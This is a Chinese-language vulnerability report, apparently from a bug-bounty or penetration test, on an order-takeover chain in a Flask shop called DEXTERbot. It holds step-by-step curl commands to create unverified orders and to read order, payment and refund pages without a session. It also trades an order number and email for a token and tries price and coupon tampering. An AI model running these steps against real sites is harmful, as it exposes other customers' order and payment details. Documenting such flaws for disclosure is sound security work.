# DEXTERbot 订单接管链：任意邮箱免验证建单 + /query 订单号换 token + /o/{token} 无会话读取

## 一句话

下单接口不校验邮箱真实性（无验证邮件、无验证码，仅蜜罐字段 `website`），任意邮箱即可建单并拿到 32 位 token；`/o/{token}/pay|status|refund` 三个读接口不校验 `dx_session` 会话归属；更关键的是 `/query` 可凭「订单号 + 下单邮箱」换回该单 token——知道他人订单号与邮箱即可接管订单读取。token 生命周期不随订单关闭失效。

## 前置条件

- 零账号、零登录态；任意可收信或不存在的邮箱。
- 直连：`curl -sk --noproxy '*'`（走平台代理可能 TLS 失败/改写响应）。
- 站点为 Flask + Flask-WTF（下单表单含 `_csrf`，action `/p/plus/buy`）。

## 复现步骤

### 0) 取会话与 CSRF

```bash
H=https://<target>
curl -sk --noproxy '*' -c cj.txt "$H/p/plus" -o p.html
CSRF=$(grep -o 'name="_csrf" value="[^"]*"' p.html | head -1 | sed 's/.*value="//;s/"//')
# Set-Cookie: dx_session=...
```

### 1) 任意邮箱免验证建单，直接拿到 token

```bash
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/p/plus/buy" \
  --data-urlencode "_csrf=$CSRF" \
  --data-urlencode "email=probe.<rand>@example.com" \
  --data-urlencode "agree=1" -D - -o /dev/null
# HTTP/2 303，Location: /o/<32位token>/pay
```

实测：用 mail.tm 真实信箱接单，下单后 **0 封邮件** ⇒ 无邮箱验证；仅有 `website` 蜜罐字段。订单号格式 `DX` + `YYMMDD` + 8 位大写字母数字（如 DX26111169XCJZKS）。

### 2) 清空 Cookie 后读三个接口（核心判据）

```bash
T=<上一步的32位token>
curl -sk --noproxy '*' "$H/o/$T/pay"    -o pay.html    -w 'pay %{http_code} %{size_download}\n'
curl -sk --noproxy '*' "$H/o/$T/status" -o status.json -w 'status %{http_code} %{size_download}\n'
curl -sk --noproxy '*' "$H/o/$T/refund" -o refund.html -w 'refund %{http_code} %{size_download}\n'
```

实测（无任何 Cookie）：

| 请求 | 结果 |
|---|---|
| `GET /o/<T>/pay` | 200 / 约 16KB，含订单号、Plus 月卡、¥130.00、支付宝二维码、剩余付款时间 |
| `GET /o/<T>/status` | 200 JSON `{"status":"pending_payment","label":"待付款","expires_in":...,"step":1,"next_poll_ms":3000}` |
| `GET /o/<T>/refund` | 200 / 约 7KB，含「申请退款 · 订单号 · Plus 月卡 · ¥130.00」 |
| `GET /o/<T>` | 302 → `/pay` |

### 3) /query 订单号 + 下单邮箱换 token（接管关键）

打开/请求 `/query` 查询页，提交「订单号 + 下单邮箱」；命中后返回/跳转该单的 `/o/<32位token>/...` 能力 URL。

```
POST/GET /query    （字段名以页面表单与前端 JS 为准，不要凭空猜 JSON key）
order_no = DX26111169XCJZKS
email    = <下单邮箱>
→ 返回/跳转 /o/<32位token>/pay
```

这是从「知道订单号+邮箱」到「无会话读取订单」的桥；没有邮箱则无法换回 token。

### 4) token 不随订单关闭失效

```bash
curl -sk --noproxy '*' "$H/o/<已关闭订单的token>/status"
# 200 {"close_reason":"订单创建失败","expires_in":null,"label":"已关闭",
#      "next_poll_ms":0,"status":"closed","step":1}
# 同一 token /pay → 302（页面不再渲染支付，但状态仍可读）
```

### 5) 不可枚举对照（必做）

```bash
curl -sk --noproxy '*' "$H/o/test/status"               # 404 {"error":"not_found"}
curl -sk --noproxy '*' "$H/o/abc123/status"             # 404
curl -sk --noproxy '*' "$H/o/DX261021K7QM3PZA/status"   # 404（订单号不能当 token）
```

token 为 32 位 base64url 随机串，不可枚举；订单号与 token 解耦。

### 6) 写侧防护对照

```bash
# 带会话 + 正确 _csrf → 303 回 /pay；缺 _csrf → 400 {"error":"Bad Request"}；GET → 405
curl -sk --noproxy '*' -b cj.txt -X POST "$H/o/$T/refresh" --data-urlencode "_csrf=$CSRF" -D - -o /dev/null
curl -sk --noproxy '*' -b cj.txt -X POST "$H/o/$T/refresh" -D - -o -
curl -sk --noproxy '*' "$H/o/$T/refresh" -o /dev/null -w '%{http_code}\n'

# 退款：无 CSRF → 页面已过期；带 CSRF → 400 请先勾选确认；ack=1 → 400 请选择退款原因；
#        ack+reason 任意组合 → 429 操作太频繁（未发现绕过）
```

### 7) 价格 / 优惠券参数被服务端忽略

```bash
curl -sk --noproxy '*' -X POST "$H/p/plus/buy" -b cj.txt \
  --data-urlencode "_csrf=$CSRF" --data-urlencode "email=x@example.com" \
  --data-urlencode "agree=1" --data-urlencode "price=0.01" \
  --data-urlencode "coupon=-100" --data-urlencode "plan=pro"
# 303 后 /pay 金额仍 ¥130.00；price=0 仅生成 status=closed、close_reason="订单创建失败" 的废单
# 30 个候选优惠码 quote 全部返回同长 53B {"message":"优惠码无效或已停用","ok":false}
```

## 判据

**成立**需同时满足：
1. 任意邮箱建单成功且收信 0 封（无邮箱验证）；
2. 完全无 Cookie 读 `/pay` `/status` `/refund` 均 200 且含真实订单字段；
3. `/query` 能以「订单号 + 下单邮箱」换回 token；
4. 订单关闭后 `/status` 仍 200；
5. 随机 token / 订单号 404（排除全站兜底）。

## 影响边界

- 泄露：订单号、商品、金额、收款方/二维码、实时支付状态、退款页金额；不泄露账号密码、余额、订单列表。
- 接管前提是同时知道订单号与下单邮箱（或已持有 token 链接）。
- 读侧无会话校验；写侧有 CSRF + ack + reason 三重校验并伴随 429 频控，未发现绕过。

## 失败时的常见原因

1. **把订单号当 token**：`DX...` 订单号不是 URL token，直接打会 404。
2. **token 复制错**：32 位大小写敏感，缺字符/换行即 404。
3. **走了代理**：200 变 000 或 body 被截断，必须 `--noproxy '*'`。
4. **只测 `/o/<T>`**：该路径 302 跳 `/pay`，不是失败。
5. **把写侧 CSRF 400 当作读侧有鉴权**：CSRF 只覆盖写，读侧仍无会话校验。
6. **/query 字段名猜错**：按页面表单/JS 核对，不要凭空猜 JSON key。